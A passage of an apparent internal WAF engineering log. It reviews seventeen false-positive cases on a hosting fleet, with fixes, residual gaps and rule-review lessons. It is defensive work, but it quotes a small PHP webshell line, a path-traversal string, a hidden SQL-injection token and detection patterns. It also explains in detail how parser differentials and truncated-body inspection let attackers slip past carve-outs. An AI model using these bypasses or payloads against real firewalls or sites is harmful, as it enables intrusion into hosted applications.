   the test plans of PR #912 and PR #969).
5. **Stage the fix at the rule's current mode**, never tighter. Promotion is a
   separate decision gated on `cfm webtop waf hit-rates`.

### FP case 1 — `WAF_LONG_PATH` on `data:` URI / base64 template artifacts

**Shape:** 84 hits in 4 days, mostly AS32934 (Facebook) on two sites. Paths
like `/data:text/javascript,setTimeout(…` and
`/templates/…/css/data:image/svg+xml;base64,…`, plus `image/jpeg;base64,…`
from one Greek user's session.

**Why it tripped:** template output followed as a URL. Bricks Builder emits
`<script src="data:text/javascript,…">`, which `facebookexternalhit`
dereferences as a relative URL; SP Page Builder emits an unquoted
`url(data:…;base64,…)` in CSS; a broken `<img>` puts base64 in the path. The
rule ("one path segment ≥ 800 bytes = stuffed payload") had no notion of a
template artifact.

**Fix (PR #912):** rule 102 (then `detect_long_path_segment`) skips when the path contains
`;base64,` or `data:<type>/<subtype>[,;]` anywhere. Path-wide, because base64
contains `/` and splits into many segments. Loophole, accepted: prefixing
`;base64,` suppresses **only** this rule; RCE, traversal, SQLi and the base64
scorer still read the content. 84 → 3 (all 3 real).

**Lesson:** before a length or substring rule on the path, ask what a CMS
template can put in HTML that a crawler follows as a URL: inline `data:` URIs,
`srcset=` strings, unquoted `url(…)` in CSS.

### FP case 2 — `WAF_XSS` matching `onerror=` inside `creationError=`

**Shape:** a WordPress admin using WPML's translation editor:
`/wp-admin/edit.php?…&ateJobCreationError=101&jobId=63`.

**Why it tripped:** `detect_xss` (302, then in Lua) used a plain substring find for `onerror=`,
which sits inside `creati`**`onerror=`**. A real event-handler attribute is
preceded by a delimiter; the tests only used payloads that had one.

**Fix (PR #912):** anchor each handler on a word boundary (`%f[%w]`), keeping
the cheap plain `has()` precheck so clean requests pay no pattern cost.

**Lesson:** a token that is an English word or code fragment (`onerror=`,
`onload=`, `eval(`, `system(`) needs a word-boundary anchor, and a test with
the token inside a longer identifier.

### FP case 3 — `WAF_BAD_UTF8` on legitimate non-UTF-8 traffic

**Shape:** 772 hits in 4 days, all Greek residential users on Greek WordPress
shops: media uploads, post saves, plugin installs, a Facebook ad landing page.

**Why it tripped:** a port of Coraza's `validateUtf8Encoding`, but over the
whole args+body with all six tags (Coraza scopes it to `ARGS_NAMES` /
`ARGS_VALUES`). Legit traffic is not UTF-8: multipart bodies carry binary
files; pre-charset themes post ISO-8859-7 (`%D0` = "Π" reads as a lead byte
with no continuation); `facebookexternalhit` truncates URLs mid-escape.

**Fix:** report only the bypass tags `UTF8_OVERLONG`, `UTF8_SURROGATE`,
`UTF8_OUT_OF_RANGE` (plus `0xC0`/`0xC1` leads as overlong); PR #969, 772 → 0.
Then skip the body walk on `multipart/form-data`: JPEG SOF markers
(`0xFFC0`/`0xFFC1`) fired `UTF8_OVERLONG` on every product-photo save. URL,
args and non-multipart text bodies were still walked. A later 30-day review
found 2 hits, both FP: rule 611 shipped `disabled`, and was removed on
2026-12-27 ("Rules removed").

**Lesson:** "not UTF-8" is not "attack". Report only bypass primitives
(overlong, surrogate, out-of-range, RFC-3629-forbidden leads).

### FP case 4 — `WAF_SSRF:SSRF_FTP` on WP All Import admin pages

**Shape:** one Greek admin on
`/wp-admin/admin.php?page=pmxi-admin-manage&id=11&action=options`.

**Why it tripped:** WP All Import (and WPvivid, UpdraftPlus, BackWPup) store
`ftp://` URLs as configuration, and the settings page echoes them back.

**Fix (PR #969):** on `^/wp-admin/`, suppress the `SSRF_FTP` tag only. FILE,
GOPHER, DICT, LDAP, TFTP, STRATUM, SFTP and the IP-obfuscation tags still
fire there.

**Lesson:** before adding a scheme, check whether top WordPress / Joomla /
Drupal / Magento plugins store it as config. `ftp://`, `sftp://`, `s3://` are
likely; `gopher://`, `dict://`, `file://` are not.

### FP case 5 — `WAF_PHP_ENCODED_OPENER` on WPCode snippet saves

**Shape:** two Greek admins saving PHP snippets in WPCode
(`admin.php?page=wpcode-snippet-manager`, `admin-ajax.php`).

**Why it tripped:** WPCode (and Code Snippets, Insert PHP Code Snippet)
serialise the snippet in base64, so the body holds `PD9waHA…`, base64 of
`<?php`. The rule looks for encoded openers as a smuggling signal.

**Fix (PR #969, then audit F11):** 437 / 438 are suppressed on `/wp-admin/*`,
where cookie auth gates the admin tooling. F11 found that assumption wrong
for `admin-ajax.php` and `admin-post.php`: they serve `nopriv` actions
pre-auth. The edge cannot tell a WPCode save from a nopriv attack (both are
base64 `<?php`; the WP cookie is spoofable), so enforcing there would repeat
this case. The split: 437 (JS `\x` hex) stays suppressed on all `/wp-admin/`;
438 (base64) is **`logonly`** on those two pre-auth endpoints (a logonly hit
never reaches autoblock, which ingests `action=block` only) and suppressed on
the rest of `/wp-admin/`. Elsewhere 438 is `block` and armed. Watch rule 438
on an admin-ajax URI to separate attacks from WPCode noise before any change.

**Lesson:** a body rule for code shapes (PHP openers, SQL keywords, JS calls)
needs an answer for "which admin tooling writes this?": `/wp-admin/`,
phpMyAdmin, Adminer, Joomla administrator, cPanel File Manager, DirectAdmin,
theme/plugin editors.

### FP case 6 — `WAF_UPLOAD_CONTENT:UPLOAD_PHP_TAG` on WP migration-plugin imports

**Shape:** repeated `block` (rule 402) on
`POST /wp-admin/admin-ajax.php?action=WMW_import` from one Greek admin with a
live wp-admin session, Referer `admin.php?page=WMW_import`. The Website
Migration plugin uploads a whole-site backup as a ~90-minute stream of
chunked `multipart/form-data` POSTs, each large enough to spool to disk
(`client_body_temp`).

**Why it tripped:** a WordPress backup *is* PHP source, so the chunks carry
literal `<?php`. Rule 402 deliberately has no admin-ajax carve-out (upload
exploits land there), and the legit-PHP-upload allowlist
(`is_known_legit_php_upload_endpoint`) knows only the installer endpoints.
`UPLOAD_CONTENT` is autoblock-armed, so a customer mid-migration can also
earn a 6 h nft ban.

**Fix: operator-side, temporary, rule-scoped exclude** for the length of the
migration. The operator knows a migration is running; the edge cannot:

```
cfm webtop waf exclude add    /wp-admin/admin-ajax.php --type path --rule 402 --scope mtgtravel.gr
# ... run the import, then remove exactly what you added:
cfm webtop waf exclude remove /wp-admin/admin-ajax.php --type path --rule 402 --scope mtgtravel.gr
```

`--scope <vhost>` pins it to the one site; without it the path+rule exclude
applies on every vhost. A full-site backup also tends to trip 305
(`php://input` strings, runs before 402), 301 (a SQL dump) and 329
(serialized objects; a 329 exclude also covers rule 333, the same object
sent with a WordPress login cookie): add them to the same temporary exclude
(`--rule 402 --rule 305 --rule 301 --rule 329`) and remove them all after.
Every other rule, path and vhost keeps full inspection. The cfm-admin WAF
excludes card does the same add/remove.

**Rejected: an automatic `action=`-keyed carve-out.** A draft keyed on
`action=WMW_import` shipped on the branch and was reverted after adversarial
review. It is unsound for two independent reasons:

1. **Parser differential.** admin-ajax dispatches on `$_REQUEST['action']`,
   and a POST-body `action` overrides the query (`request_order=GP`, last
   duplicate wins). A matcher must rebuild PHP's `parse_str` + rfc1867 in
   Lua, and review found four request differentials against real PHP where
   the matcher saw `WMW_import` and PHP dispatched an attacker's
   `wp_ajax_nopriv_*` handler: an in-data fake `--boundary--`, a decoy
   `filename=` in another part, a bare-`LF` header terminator, an all-`LF`
   body. Each exploited a walker that failed open on ambiguity.
2. **Windowed body vs full-body dispatch (fatal even with a perfect
   parser).** The edge reads the first `waf_body_max_len` (32 KB); PHP reads
   all of it, and real migration chunks are larger than the window. An
   attacker puts the webshell in the first 32 KB and `action=evil` past it.
   Granting when no conflicting action is visible is bypassed; failing closed
   on a truncated body denies every real migration. No fail direction is both
   safe and useful.

**Lesson:** chunked migration/backup imports (WMW, All-in-One WP Migration,
Duplicator, WPvivid) are a third "legitimately uploads PHP" shape, next to
installers and code editors. When an exemption would key on an
attacker-movable routing key (`$_REQUEST`-style) **and** the scanner sees
only a prefix of a body the backend reads in full, the answer is an
operator-driven, temporary exclude, not a detector carve-out.

### FP case 7 — `WAF_UPLOAD_CONTENT:UPLOAD_PHP_TAG` on the String Locator file editor

**Shape:** `block` (402) on `POST /wp-json/string-locator/v1/save` from an
authenticated admin, Referer the plugin's editor. Blocked, the admin fell
back to cPanel File Manager.

**Why it tripped:** String Locator is an in-browser theme/plugin file editor.
Save POSTs the whole edited file (`functions.php` …), which starts with
`<?php`.

**Fix (in code, unlike case 6):** `is_known_legit_php_upload_endpoint`
(`cfm_waf_util.lua`) matches `^/wp%-json/string%-locator/`. Like every entry
there it stands down the body-PHP scanners on that path: 401, 402, 403, the
431, 434, 436 and 439 `WAF_BACKDOOR` body rules, 415 and 417. Every URI rule still runs, as do
414 (its own media allowlist) and 437/438 (their own `/wp-admin/` carve-out).

A site without pretty permalinks sends the same REST call as
`/index.php?rest_route=/string-locator/v1/save`. That form is **not** exempt:
`/index.php` is also the front controller of any other app on the account,
which may route on its own query or body fields (OpenCart `route=`, Joomla's
`option` / `task`, read from POST too). Keyed on `rest_route`, that app's
upload would skip every body-PHP and upload rule. A matching rule was built
and removed in review (2026-11-24). Such a site gets a rule-scoped exclude
(`--type path --rule <id> --scope host`).

**Residual of the path form.** An app that rewrites unknown paths to
`index.php` (Joomla with SEF URLs, Laravel, OpenCart with SEO URLs) answers
`/wp-json/string-locator/...` too, and can route that request on its own
fields with these rules off. Not closed yet: the allowlist would have to
exclude foreign routing fields, which it cannot name for every app.

**Why it is safe here and not in case 6:**
1. *Routing key.* On WordPress the REST path is what routes the request; no
   body field makes WP dispatch another handler, and it is in the request
   line, never past the body window. (Another app that answers the same path
   can route on its own fields: the residual above.)
2. *Reachability.* `/save` sits behind the plugin's `permission_callback`
   (`edit_themes` / `manage_options`), the same trust boundary as the
   installer and Code Snippets. admin-ajax also serves pre-auth `nopriv`
   handlers.

The edge does not, and cannot, authenticate the caller (a WP logged-in cookie
is HMAC-signed with per-site secrets the edge does not hold). It does not
need to: without the plugin the path 404s; an unauthenticated caller is
refused by the plugin; a holder of `edit_themes` can already write PHP with
the native theme editor.

**Lesson:** a path-keyed PHP-upload carve-out is safe only when the endpoint
enforces its own auth and standing down the body-PHP scanners grants nothing
an authorised user could not already do.

### FP case 8 — `WAF_BAD_UA` (201) challenging payment-gateway webhooks

**Shape:** Viva Wallet webhooks (`application/json`, no User-Agent, Accept or
Referer) to `…/viva_webhook.php` and
`/index.php?wc-api=wc_vivawallet&vivawallet=webhook` on three shops. ~440
payment notifications a day got a challenge, which a server-to-server POST
can never solve.

**Why it tripped:** 201 drops its NO_ACCEPT / NO_REFERER penalties on
machine-style endpoints, but two entries could
never match: the detector gets the decoded path only, so `/?wc-api=` matched
nothing, and `/webhook` needed a leading slash (`viva_webhook.php` has none).

**Fix (in code):** `webhook` matches anywhere in the path (the per-provider
entries it subsumes were removed). `is_front_controller_machine_query` (then
`is_wc_api_callback`) reads the query for a
non-empty `wc-api`, only on `…/` and `…/index.php`, so `?wc-api=1` on a probe
path relaxes nothing. Machine-style suppresses only the two +1 header
penalties; the empty-UA +2, the sensitive-file +4 and the score-99 scanners
still apply. 30-day check: ~15 non-Viva score-4 hits fleet-wide, none on a
path the new patterns match, pinned as negatives in
cfm-edge's `modules/cfm_waf/tests` (`heads.rs`, `fixtures/line_cfm.tsv`).

**Lesson:** a detector that sees only the decoded path cannot match a query
pattern; test each allowlist entry against the input the detector really gets.

**Follow-up (2026-12-04): the shape, not the path.** Two more gateways were
challenged the same way: TBI Bank's `/tbi_status_update_<n>.php` (a receiver
each shop names itself; qualityweb) and Viva's WooCommerce plugin on
`/index.php?rest_route=/wc_vivacom_smart/v1/payments_methods_endpoint`
(earth, ~120 in 2026-11). A path list cannot keep up with names a site
chooses, so two more inputs now count as machine-style:
- `?rest_route=` whose value is a route (starts with `/` or `%2F`), on `…/`
  and `…/index.php` only (the plain-permalink form of `/wp-json/`;
  `is_front_controller_machine_query` reads both keys). `rest_route=1` on
  another app's `/index.php` relaxes nothing.
- A JSON body (POST / PUT / PATCH, `application/json` or `+json`) to a NAMED
  Host. A bare-IP Host in any spelling (trailing dot, IPv4-mapped IPv6) or a
  missing Host does not qualify.

Evidence: a 14-day read of rule 201's score-4 hits on all 8 edge nodes
(2026-12-04). Every JSON-to-named-host hit (69) was a webhook. The attacks at
that score were form posts (~620 no-UA comment spam), XML (xmlrpc, EWS
probes), and JSON to a bare-IP Host (~55 `/cgi-bin/webapi` router / camera
exploits). They keep firing and are pinned as negatives in the same test.

### FP case 9 — `WAF_RCE:PHP_OBJECT_INJECTION:BASE64` (329) on Joomla automated updates

**Shape:** `block` on `POST /index.php?jautoupdate=1`, UA
`Joomla.org Automated Updates Server`, from AWS. WAF_RCE is armed, so the
update server was nft-banned and pushed to the fleet blacklist for 7 days:
no Joomla site could auto-update.

**Why it tripped:** Joomla 5.4+ runs the extraction script through the front
controller (`index.php` requires `com_joomlaupdate/extract.php` when
`jautoupdate` is set). `extract.php` reads `password`, `instance`, `task`,
and `instance` is `base64(serialize(ZIPExtraction))`, a genuine object
marker. The Akeeba carve-out keyed on the admin-side `extract.php` path.

**Fix (in code), keyed on the payload, not the route.** A path key would open
329 for every Joomla request, and `?jautoupdate=1` is attacker-appendable
(WordPress ignores it). `is_joomla_autoupdate_request` passes only when all
hold:
- `…/index.php` with a non-empty `jautoupdate` (last duplicate wins);
- every query/body parameter is one `extract.php` reads, each exactly once;
- `task` is `startExtract`, `stepExtract` or `finalizeUpdate`;
- `password` / `jautoupdate` carry no object/enum/reference marker, raw or in
  their full base64 decode;
- every object in the fully decoded `instance` is `ZIPExtraction` or
  `stdClass` (`extract.php`'s `allowed_classes`); any `E:` or `r:`/`R:`
  disqualifies, and every class is checked, not the first.

The decode matches PHP's: class names by their length prefix, canonical base64
only (nginx stops at the first `=`, PHP's non-strict decode carries on, so
`b64(clean)=b64(gadget)` would otherwise hide the gadget). Anything it cannot
vouch for falls through to the detector: a partly read body (Content-Length
≠ what was read), a non-form body, a repeated parameter, a key PHP rewrites
(NUL, leading space, `.`, `[`), a value that does not decode. Tests:
`scripts/tests/cfm_waf_object_injection_joomla_autoupdate_test.lua`.

**Lesson:** when the legitimate request carries a real attack marker, key the
exemption on the full payload matching exactly what the consumer accepts.

### FP case 10 — `WAF_CMD_PARAM:CMD_CMD` (310) on WP File Manager

**Shape:** `challenge` on
`/wp-admin/admin-ajax.php?action=mk_file_folder_manager&_wpnonce=…&cmd=rm`
(and `cmd=mkdir`) from a site admin: every delete / new folder in the
plugin.

**Why it tripped:** wp-file-manager is elFinder, whose verbs `rm` / `mkdir` /
`ls` / `chmod` are shell command names. The elFinder carve-out knew only
Joomla's `task=connector`.

**Fix (in code):** the carve-out also accepts the plugin's admin-ajax action,
only on `…/wp-admin/admin-ajax.php` and only for a pristine single elFinder
verb. The query `action` is no routing proof (case 6), but none is needed: a
bare verb carries no payload on any handler, while a metacharacter, a path or
a non-verb still fires.

**Lesson:** a carve-out that only admits payload-free values does not need a
trustworthy routing key.

310 is a `block` since 2026-12-27 (ban held), so a verb that this carve-out does
not know is a 403, no longer a page to solve.

### FP case 11 — cPanel File Manager save / upload on `cpanel.X:443` (404 / 402 / 401)

**Shape:** a cPanel user on `cpanel.<domain>`. File Manager's **Save
Changes** (`POST /cpsess<N>/json-api/cpanel`, form-urlencoded, the PHP file as
the body) got 403 from 404 `WAF_PHP_WEBSHELL_BODY:RAW_EXEC`: `challenge_v2`,
turned into `block` by `post_clearance_action` (cleared client, high-risk
family). The editor reports it as "Your login session has expired", and
cPanel's `access_log` shows no save. `.php` uploads
(`/cpsess<N>/execute/Fileman/upload_files`) got 402 and 401. After a fresh
login the save got a `challenge_v2` 303, which an XHR cannot solve.

**Why it tripped, and the fixes (in code):**

1. *Detector.* `has_php_callable` read `$this->db->exec(` (PDO) as the global
   `exec()`: `<?php` (+2) plus exec (+3) hit the threshold of 5. No longer
   counted: `->name(` / `?->name(` with the arrow glued to the name
   (whitespace or a newline allowed before the arrow, the PSR-12 fluent
   chain), unless the `-` belongs to `--` (`$i-->system(` is
   `($i--) > system(…)`); `::name(` right after an operand; a one-line
   declaration `function name(` / `function &name(`. Still counted (fail
   closed): `$db -> exec(` (space after the arrow), a declaration split
   across lines, the global builtin, `@exec(`, `\exec(`. A whitespace-tolerant
   draft let a comment steer it (`<?php //->\nsystem($_GET[c]);` scored 4).
   The reason tag names only a call that scored (severity test 67b).
2. *Edge parity.* The panel listeners (2083/2087/2096) always passed cPanel's
   API / SSO / transfer endpoints through (`cfm_panel.lua` step 1,
   `cfm_panel_hosts.is_panel_api_or_sso`, the single copy of that list). The
   proxy subdomain on 80/443 ran the full WAF and vhost challenge on the same
   request. `cfm.lua` Step 0d now passes them to origin under three gates:
   - **host:** `cpanel.` / `whm.` / `webmail.` (not `mail.` / `webdisk.`) on
     a registrable domain: at least three labels, and exactly three only if
     the middle one is not a second-level name under a two-letter ccTLD. A
     prefix + public suffix (`webmail.gr`, `cpanel.com.gr`, `whm.co.uk`) is a
     tenant's own domain, whose vhost comes before cPanel's proxy vhost. The
     list is a heuristic (`SECOND_LEVEL_LABELS`), not the Public Suffix List.
   - **path:** only `/cpsess<N>/{json-api,execute,xml-api,login,websocket}/`
     (`is_session_api`, case-insensitive because the Go engine sees
     lowercased URIs), the subset of the ports' list that is cPanel's own UI.
     `/cpsess<digits>/` is cPanel's alone; the rest of the list (`/api/`,
     `/session`, `/execute/`, `/json-api/`) are ordinary app route names.
     Token API clients use `:2083`/`:2087`, where the full list applies.
   - **node:** `proxysubdomains=1` **and** `proxysubdomainsoverride=0` in
     `/var/cpanel/cpanel.config` (`proxy_hosts_reach_panel`; one worker reads
     it every 60 s into `cfm_decisions`; unreadable or absent = off). Only
     then does every such Host reach cpsrvd: the catch-all proxy vhost takes
     it and no tenant can own a real `webmail.x`. Elsewhere (DirectAdmin,
     proxy subdomains off, override on) Step 0d is off, and fix 1 still covers
     the PDO save.

   **Why the gates matter:** without them a spoofed `Host: cpanel.x` would
   walk past the WAF into a docroot. Step 0d runs after Step 0b (UA
   emergency), 0c (fingerprint `deny`) and the POST resume, and, like the
   panel ports, **skips the WAF, the challenge and Step 3** (traffic rules,
   the per-IP L7 decision). cpsrvd still authenticates every request; nft
   blocks, autoblock included, still apply. The decision engine mirrors all
   three gates (`panel_session_api.go`, in `engine.go` ingest after the access
   ring, so `edge_access_tail` still shows these requests), so File Manager
   traffic does not score its user as a scanner; the node gate matters there
   too, or a spoofed Host would hide a flood from the engine. Parity: the Go
   test reads the lists out of `cfm_panel_hosts.lua`, and both sides run
   `scripts/tests/fixtures/panel_session_api.txt`. `cfm_panel.lua` without the
   module passes nothing (fail closed, ERR at most once a minute); a worker
   with an older copy re-loads the file at most once a minute.
   Residual: a domain whose own vhost has a wildcard `*.example.com` alias
   ahead of the proxy vhost sends `cpanel.example.com` to its docroot.

**Lesson:** a pass-through keyed on Host must prove the Host reaches the
trusted backend, on this node, before it trusts the path.

### FP case 12 — `WAF_HEADER_VULN:HEADER_IF_WEBDAV` (603) on WebDAV sync clients

**Shape:** the Nextcloud desktop client deleting synced files:
`DELETE /remote.php/dav/files/<user>/<file>` with an RFC 4918 `If:` header.
603 read any `If:` as CVE-2017-7269 and pushed a `challenge_v2`; the delete
failed, and because the decision is per IP, every uncleared request from
that IP to any site on the node was challenged until 10 min after the last
retry. Over 150 h these were the **only** 603 hits on the fleet (16, no
attack).

**Why it tripped:** `If:` and `Lock-Token:` are ordinary WebDAV headers
(Nextcloud, ownCloud, Office, the Windows mini-redirector, Finder, davfs2).
The CVE is an IIS 6.0 overflow, and no node runs IIS.

**Fix:** the `If:` / `Lock-Token:` checks (`HEADER_IF_WEBDAV`,
`HEADER_LOCK_TOKEN`) were removed. A narrowed exploit-shape check was
rejected: written from memory, not the PoC, for a server we don't run. 603
keeps httpoxy (`Proxy:`) and CVE-2025-24813 (Tomcat partial
`PUT …/session` + `Content-Range`). Apache mod_dav's `If:` bug
(CVE-2006-20001) is fixed by an httpd update, not by blocking every WebDAV
client. Test: cfm-edge's `modules/cfm_waf/tests/heads.rs`.

**Lesson:** a header's mere presence is a signal only if no legitimate client
sends it, and a CVE rule must target software the fleet runs.

### FP case 13 — `WAF_CTRL_CHARS` (601) on Socket.IO long-polling

**Shape:** a browser sending `POST /socket.io/?EIO=4&transport=polling` with a
`text/plain` body. Engine.IO v4 joins the packets of one polling POST with
`0x1E`; 601 read any byte in `0x0E-0x1F` as a payload and pushed a
`challenge_v2`, which an XHR cannot solve. Rare (a client polls only before
upgrading to websocket, or when websocket is blocked), but every Socket.IO
app can send it.

**Fix:** `0x1E` left 601's **body** scan. It is framing beyond Socket.IO:
Engine.IO v4 under any mount path, ASP.NET SignalR's JSON protocol (handshake
over long-polling / SSE included), RFC 7464 json-seq. A carve-out keyed on
`/socket.io` + `EIO=4` + `transport=polling` was rejected in review: it
missed those and custom paths. The query leg keeps the full byte set (none
of these protocols put `0x1E` there); every other control byte still counts.
Test: `scripts/tests/cfm_waf_ctrl_chars_record_separator_test.lua`.

**Decided: the query leg stays raw (no `%01` decoding).** Measured over the
8 edge nodes' access logs, 11-18 Nov, ~240 M requests: six queries carried an
encoded byte decoding would turn into a hit (`%01`-`%08`, `%0B`, `%0C`,
`%0E`-`%1F`), none an attack (GPTBot on a site's broken opensearch link; a
cPanel File Manager folder named with PNG header bytes). Decoding would add
challenges and catch nothing. The count misses request bodies and requests
nginx refuses itself (`access.bad_request.log`): re-measure before changing
it.

**Known limit:** Python's `str.split()` and Java's
`Character.isWhitespace()` treat `0x1C-0x1F` as whitespace, so
`union\x1eselect` in a body passes 301 and no longer trips 601. It matters
only to a Python / Java app tokenising that way; MySQL, PostgreSQL and the
shell do not, and `0x1C`, `0x1D`, `0x1F` still trip 601.

The rest of 601 in the same week (56 hits): 8 were the Optimization
Detective beacon under a language prefix (`/en/wp-json/…`, fixed), 47 came
from datacenter addresses (`Go-http-client` `POST /` with text bodies, Psiphon
`/inproxy-broker`). None was a visitor.

**Lesson:** a byte that is framing in a common protocol cannot be a payload
signal in a body; carve out the byte, not one app's path.

### FP case 14 — `WAF_UPLOAD_CONTENT` (402 / 415) on a plugin zip under `/wp/`, and a Jetpack zip

**Shape:** a plugin `.zip` uploaded from `plugin-install.php` to
`/wp/wp-admin/update.php?action=upload-plugin` (titan, a staging site, a
Greek ISP, four blocks on 2026-12-05/06, 415 `UPLOAD_PHP_TAG_DEEP:zip`).
WordPress there lives in its own directory (`siteurl` = `/wp`, home = `/`),
so the admin is `/wp/wp-admin/`. The installer is exempt from the body-PHP
rules (`is_known_legit_php_upload_endpoint`) only at the exact root path
`/wp-admin/update.php`.

**Remedy: a rule-scoped exclude** (applied 2026-12-19):
`cfm webtop waf exclude add /wp/wp-admin/update.php --type path --rule 415 --scope <host>`.
In six weeks of 402 / 415 hits on 8 nodes (2026-11-06..12-19) this was the
only plugin upload under a prefix that was blocked, and the access logs
(3-7 days) showed every plugin / theme upload at the root path, none under
a renamed admin path. 402 / 415 see `<?php` only in a zip entry STORED
without compression; most plugin zips are deflated and pass anyway.

**Rejected: exempting `*/wp-admin/update.php` (any prefix) in code.** Built
and dropped after two independent reviews (2026-12-19):
- a prefix can be a second app: a subdirectory with its own front
  controller (`/shop/.htaccess` -> `/shop/index.php`) answers
  `/shop/wp-admin/update.php` itself, with the upload rules off; at the root
  the real WordPress file always answers. That no other CMS has a
  `wp-admin` does not matter: the attacker picks the URL;
- narrowed to "every file part a `.zip`, read over the whole body", it still
  let through `s.php.zip` (Apache's `AddHandler` runs it), an app that names
  the stored file from another field, and, without cfm-edge's facts, any
  bytes named `.zip`.

**The general fix, not built yet** (`docs/ROADMAP.md` §1): exempt a
prefixed installer only when `<docroot>/<prefix>/wp-admin/update.php` exists
on disk. Apache then runs WordPress's own file, never another app's front
controller. The daemon knows the cPanel docroots; the edge asks only for a
POST with `action=upload-plugin|upload-theme`. It does not cover an admin
path renamed by a rewrite (Hide My WP style): the file is not at the URL's
path there.

**Not changed: a zip with PHP in it outside the installer.** The same six
weeks held two other zip uploads with PHP inside:
- an attack, earth 2026-12-16: a 215-byte zip as an icon-font upload through
  `admin-ajax.php`, from a hosting network (402 block);
- Jetpack, titan 2026-12-17: WordPress.com's media upload
  (`admin-ajax.php` with Jetpack's signed query, from Automattic's network)
  of a 67 KB zip into the media library (402 block, 403 only).

A zip carrying PHP is blocked on every path but the installer, whoever
sends it: the same upload through `async-upload.php` is blocked too, so
exempting Jetpack would give WordPress.com more than the site's own admin.
The edge cannot verify Jetpack's signature (it needs the site's token); a
carve-out keyed on Jetpack's networks (as for XML-RPC,
`is_known_legit_xmlrpc`) is possible, but was not taken for one upload in
six weeks. A site that needs it gets a rule-scoped exclude of 402.
cfm-edge's facts do not read archives (ClamAV does), so 402 / 415 are the
only edge rules that see a stored entry's `<?php`.

### FP case 15 — `WAF_SSRF` (701) on a scanner's stack trace, a pasted link and a phone number

**Shape:** the kept WAF logs of the 8 edge nodes (6–19 November and 13–27
December 2026) hold 401 hits of 701. By path, address and User-Agent (the log keeps no
body) 149 were attacks, 16 were bots, and 236 were ordinary use on 18 sites:
- `SSRF_FILE`, 166 hits: a cookie-consent plugin's scan service posts its report
  to the site's REST webhook. The report names the script that set each cookie,
  as a stack frame of the scanner's own code:
  `(file:///srv/app/x.js:10:5)`. A service cannot solve a challenge, so
  no report arrived;
- `SSRF_FILE`: a post saved with a link to a file on the author's own PC
  (`<a href="file:///C:/Users/…"`);
- `SSRF_DWORD_IP`: a page with `tel://2102345678`. A Greek landline has ten digits
  and is a number an IPv4 address can be.

**Fix:** `det.ssrf_proto_tag`, asked only when `detect_ssrf_proto` hits. It takes
those three out and reads the rest again:
- a frame in brackets: `file:///`, a path of letters, digits and `_./-`, then
  `.js:<line>:<column>)`. It names no file a server could read;
- `<a … href="file:///<drive>:/Users/…`: a link of a post (an image still hits);
- a decimal number behind `tel://`. Behind any other scheme it is an address as before.

**A `C:` path is a file read on Linux too:** PHP's `file_get_contents` resolves `..` in
`file:///C:/Users/../../etc/passwd` before it looks for `/C:`. So:
- neither `file://` is let go when `../` or `..\` stands anywhere in the query or the
  body. The one report that was read (15 KB, 11 frames) has none;
- the link is let go only when nothing in the text is a known way to one for an app that
  works on it once more (`file_link_plain`): a `%xx` left after two decodes, `\u`, `&#`,
  `&period;` and its like, a backslash before a letter or digit, a sign, a space, a tag or an odd byte between the dots, a
  `<base>` / `xml:base`. It is a list, not a proof. The link's own closing quote is not
  relied on (a decoded `%22` is part of the path to the app), nor is the tag: `<a ` can
  stand in another tag's attribute.

Each `file://` is judged by itself; after them the other schemes are read, then the numbers.

**What it leaves (still hits):** a frame that the body budget cuts in half, a frame in a
`.mjs` or `.ts` file or under an `@scope` folder, a `file:` address that is a field's
whole value or an image, a file under any other path, a post with such a link and an
`&#8217;`, a `C:\Users` in its text or a block editor's `\u002d`. The 34 hits of a tracking
plugin's events were not read, so they may still come.

**Native:** cfm-edge's engine takes the same three out since version 15 (`ssrf_address`,
701's rev 2 in `configs/cfm-waf.rules`; it decides, the Lua behind it). An older engine leaves 701
out. A change to `ssrf_proto_tag` or `file_link_plain` needs the same one in cfm-edge's
`modules/cfm_waf/src/ssrf.rs`.

**Lesson:** a scheme in a text is not an address someone asks the server to
fetch. Ask what else writes it: a stack trace, an editor, a phone link.

### FP case 16 — `WAF_RCE:PHP_OBJECT_INJECTION` (333) on a WP All Import upload

**Shape:** a shop's admin uploads a product export to WP All Import and gets a
403, again and again: `POST /wp-admin/admin.php?page=pmxi-admin-settings&action=upload`,
`multipart/form-data`, with a login cookie. The export's cells hold WooCommerce /
plugin settings as PHP writes them (`O:8:"stdClass":…`), the text 329 and 333
look for.

**Fix:** `det.is_wp_all_import_upload`, asked only when 333 hits. It lets go of an
object that stands inside an uploaded FILE of that one request:
- `/wp-admin/admin.php` at the root or one directory below, so that the path cannot
  be another application's route with that ending;
- one `page` and one `action`, read as PHP reads them;
- an object in the query, in a field or in a file's name still blocks.

329 (the same object with no login cookie) is unchanged: the plugin's page asks
for a login.

**Lesson:** a file that is data to the application may hold any text. The marker
matters in what the application unserializes, which is a field.

### FP case 17 — `WAF_XSS_BODY` (330) on editors CFM does not know

**Shape:** in its logonly burn-in, 330 hit HTML that a site's own staff save:
course pages, shop descriptions, page builders outside `/wp-admin/`. The gates for
a login CFM knows (WordPress, `Authorization`, the admin paths) do not cover every
CMS.

**What told them apart:** each of those requests came from a page of the same
site and said so in `Referer`. The attackers' had no `Referer`, or a search
engine's. One more kind was legitimate: a program that posts with a key of its own.

**Fix:** `det.xss_body_own_client`: a same-site `Referer` or `Origin`; neither of
them and `Sec-Fetch-Site` of the same site; a header that carries a key (a
signature, an API key, an `X-…-Token` that is not a CSRF token); `/xmlrpc.php`. With it
the rule went to `challenge_v2` (2026-12-27).

**What it leaves:** a `Referer` can be forged, and an attacker who does passes 330.
It was a logonly rule, so nothing is lost, and the rules for a query (302) and for
known exploits do not use this gate. A real visitor whose browser sends no
`Referer` solves the challenge and the edge sends the post again, unless it is
larger than `post_resume_max_len`: then it is lost.

**Lesson:** when the false positives are of a kind and the attacks are not, gate on
that; do not list sites.

### Structural anti-patterns to check during rule review

Every one of these surfaced as a real FP above. Read new detector PRs with
them in hand.

| Anti-pattern | What to check | Case |
|---|---|---|
| Plain-substring match on a common word fragment (`onerror`, `onload`, `eval`, `system`) | Anchor on `%f[%w]` or equivalent | XSS (#2) |
| Length-based rule on the URI path | Does a CMS template inject `data:` URIs, `srcset=` strings or unquoted `url(…)` a crawler follows? | LONG_PATH (#1) |
| Generic "this isn't UTF-8" validator | Does it fire only on bypass primitives (overlong / surrogate / out-of-range), or on all non-UTF-8? | BAD_UTF8 (#3) |
| Protocol-scheme scanner over args/body | Which schemes do top WP / Joomla / Magento plugins store as config, and which does ordinary text carry (a stack trace, a pasted link, `tel://`)? | SSRF_FTP (#4), SSRF_FILE / SSRF_DWORD_IP (#15) |
